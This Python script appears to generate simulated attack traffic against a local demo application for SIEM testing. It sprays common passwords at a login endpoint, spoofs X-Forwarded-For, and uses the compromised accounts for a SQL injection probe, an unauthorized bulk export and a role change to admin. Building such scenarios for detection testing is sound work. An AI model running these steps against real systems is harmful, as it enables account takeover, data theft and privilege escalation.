import json
import sys
import time
from urllib.error import HTTPError
from urllib.parse import quote
from urllib.request import Request, urlopen


BASE_URL = sys.argv[1] if len(sys.argv) > 1 else "http://localhost:8080"
ATTACKER_IP = "203.0.113.50"


def call(method: str, path: str, body: dict | None = None, token: str | None = None, ip: str = ATTACKER_IP):
    data = None
    headers = {
        "User-Agent": "siem-demo-attack/1.0",
        "X-Forwarded-For": ip,
    }
    if body is not None:
        data = json.dumps(body).encode("utf-8")
        headers["Content-Type"] = "application/json"
    if token is not None:
        headers["Authorization"] = f"Bearer {token}"

    request = Request(f"{BASE_URL}{path}", data=data, headers=headers, method=method)
    try:
        with urlopen(request, timeout=10) as response:
            content_type = response.headers.get("content-type", "")
            raw = response.read().decode("utf-8")
            parsed = json.loads(raw) if "application/json" in content_type and raw else raw
            return response.status, parsed
    except HTTPError as exc:
        raw = exc.read().decode("utf-8")
        return exc.code, raw


def attempt_login(username: str, password: str) -> str | None:
    status, body = call("POST", "/auth/login", {"username": username, "password": password})
    print(f"credential attempt {username}/{password}: HTTP {status}")
    if status == 200:
        return body["access_token"]
    return None


def main() -> None:
    print(f"Running attack scenario against {BASE_URL}")
    tokens: dict[str, str] = {}
    attempts = [
        ("alice", "Password1"),
        ("alice", "Spring2026!"),
        ("bob", "Password1"),
        ("bob", "LetMeIn2026"),
        ("chris", "Winter2026!"),
        ("chris", "Password123"),
        ("professor", "Password1"),
        ("professor", "Spring2026!"),
    ]

    for username, password in attempts:
        token = attempt_login(username, password)
        if token:
            tokens[username] = token
        time.sleep(0.2)

    chris_token = tokens.get("chris")
    if chris_token:
        print("Using compromised low-privilege account: chris")
        call("GET", "/api/profile", token=chris_token)
        call("GET", "/api/admin/users", token=chris_token)
        payload = quote("1 OR 1=1")
        status, _ = call("GET", f"/api/student-records?student_id={payload}", token=chris_token)
        print(f"SQL injection probe returned HTTP {status}")
        status, _ = call("GET", "/api/export?scope=all", token=chris_token)
        print(f"Unauthorized full export returned HTTP {status}")

    professor_token = tokens.get("professor")
    if professor_token:
        print("Using compromised admin account: professor")
        call("GET", "/api/admin/users", token=professor_token)
        status, _ = call(
            "POST",
            "/api/admin/role-change",
            {"username": "bob", "role": "admin"},
            token=professor_token,
        )
        print(f"Admin role change returned HTTP {status}")

    print("Attack scenario complete.")


if __name__ == "__main__":
    main()

